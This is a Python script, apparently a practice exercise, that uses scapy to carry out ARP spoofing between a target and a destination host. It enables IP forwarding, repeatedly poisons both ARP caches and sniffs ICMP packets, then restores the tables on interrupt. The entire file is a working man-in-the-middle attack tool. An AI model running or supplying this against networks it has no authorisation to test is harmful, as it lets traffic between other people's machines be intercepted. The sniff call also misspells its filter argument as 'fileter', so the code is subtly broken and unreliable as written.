# Sniffing ICMP by ARP spoofing
# Using multiprocessing module to capture ICMP packet
# coding: utf-8 

import argparse 
import sys
import time

from multiprocessing import Process
from scapy.all import Ether, ARP, send, sniff, srp1

# Enabling IP forwarding to send packets between network interfaces 
def enable_ip_forward():
  ip_forward_path = '/proc/sys/net/ipv4/ip_forward'
  with open(ip_forward_path, 'w') as f:
    """
    Carrying out the same functionality as 
    sudo sysctl net.ipv4.ip.forward=1 in the command line
    """
    f.write('1')

def get_mac_address(target_ip):
  response = srp1(Ether(dst='ff:ff:ff:ff:ff:ff')/
                  ARP(pdst=target_ip, op='who-has'),
                  timeout=3, verbose=0)
  if response:
    return response.src
  return None

def spoof(target_ip, destination_ip):
  target_mac = get_mac_address(target_ip)
  """
  No need to specify the source MAC address because
  it is already noted in hwsrc by default
  """
  arp_response = ARP(pdst=target_ip, hwdst=target_mac, psrc=destination_ip,
                     op='is-at')
  send(arp_response, verbose=0)

"""
This restore function will restore the original ARP table
if Ctrl + C is pressed during the process. 
"""
def restore(target_ip, destination_ip):
  target_mac = get_mac_address(target_ip)
  destination_mac = get_mac_address(destination_ip)
  # Revert back to the original IP address and source MAC address
  arp_response = ARP(pdst=target_ip, hwdst=target_mac,
                     psrc=destination_ip, hwsrc=destination_mac,
                     op='is-at')
  send(arp_response, count=5, verbose=0)

# call-back function for the sniff function parameter
def print_packet(packet):
  packet.show()

def sniff_icmp():
  sniff(fileter='icmp', prn=print_packet)

# main 
if __name__ == '__main__':
  parser = argparse.ArgumentParser(
    description='Sniffing ICMP packets using ARP spoofing'
  )
  parser.add_argument('target', help='Target IP address')
  parser.add_argument('destination', help='Destination IP address')

  args = parser.parse_args()
  target = args.target
  destination = args.destination

  enable_ip_forward()
  
  try:
    Process(target=sniff_icmp).start()
    print('Sniffing started...')
    print('ARP spoofing commences...')
    while True:
      spoof(target, destination)
      spoof(destination, target)
      time.sleep(2)
  except KeyboardInterrupt:
    print('Restoring the network...')
    restore(target, destination)
    restore(destination, target)

